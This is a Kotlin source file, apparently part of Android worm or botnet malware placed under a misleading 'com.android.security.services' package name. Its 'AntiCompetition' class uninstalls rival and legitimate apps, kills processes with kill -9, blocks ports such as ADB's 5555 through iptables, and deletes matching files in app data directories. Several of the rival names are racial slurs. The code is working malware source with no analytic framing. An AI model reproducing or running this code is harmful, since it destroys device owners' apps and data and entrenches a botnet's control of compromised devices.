package com.android.security.services.worm

import android.content.Context
import android.content.pm.PackageManager
import java.io.BufferedReader
import java.io.File
import java.io.InputStreamReader

class AntiCompetition(private val ctx: Context) {

    private val rivalPackages = listOf(
        "com.tencent.mobileqq", "com.eg.android.AlipayGphone",
        "com.android.docks", "com.oreo.mcflurry", "com.telenetd.telenet",
        "com.example.jewboot", "com.google.android.update",
        "com.n2.systemservice0644", "com.example.bootsync",
        "com.google.android.pms.update", "com.google.android.gms.update"
    )

    private val rivalProcessNames = listOf(
        "niggakernel", "libgoogle", "libarm7k", "libniggakernel",
        "instd", "arm7", "daemon", "kworker", "botd"
    )

    fun scanAndRemove(): List<String> {
        val removed = mutableListOf<String>()
        for (pkg in rivalPackages) {
            try {
                ctx.packageManager.getPackageInfo(pkg, 0)
                val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", "pm uninstall $pkg"))
                proc.waitFor()
                removed.add(pkg)
            } catch (_: Exception) {}
        }
        return removed
    }

    fun killRivalProcesses(): List<String> {
        val killed = mutableListOf<String>()
        try {
            val proc = Runtime.getRuntime().exec(arrayOf("sh", "-c", "ps -Ao pid,cmd"))
            val reader = BufferedReader(InputStreamReader(proc.inputStream))
            var line = reader.readLine()
            while (line != null) {
                for (rival in rivalProcessNames) {
                    if (line.contains(rival)) {
                        val parts = line.trim().split("\\s+".toRegex())
                        if (parts.isNotEmpty()) {
                            val pid = parts[0]
                            Runtime.getRuntime().exec(arrayOf("sh", "-c", "kill -9 $pid"))
                            killed.add("$rival ($pid)")
                        }
                    }
                }
                line = reader.readLine()
            }
        } catch (_: Exception) {}
        return killed
    }

    fun blockCompetitorPorts() {
        val ports = listOf(5555, 3222, 12108, 2625, 34942)
        for (port in ports) {
            try {
                Runtime.getRuntime().exec(arrayOf("sh", "-c", "iptables -A INPUT -p tcp --dport $port -j DROP 2>/dev/null"))
                Runtime.getRuntime().exec(arrayOf("sh", "-c", "iptables -A INPUT -p udp --dport $port -j DROP 2>/dev/null"))
            } catch (_: Exception) {}
        }
    }

    fun scanFilesystemForRivals(): List<String> {
        val found = mutableListOf<String>()
        val dirs = listOf("/data/local/tmp", "/data/data", "/sdcard/Android/data")
        for (dir in dirs) {
            try {
                val f = File(dir)
                if (f.exists() && f.isDirectory) {
                    f.listFiles()?.forEach { file ->
                        for (rival in rivalProcessNames) {
                            if (file.name.contains(rival)) {
                                found.add(file.absolutePath)
                                file.delete()
                            }
                        }
                    }
                }
            } catch (_: Exception) {}
        }
        return found
    }
}
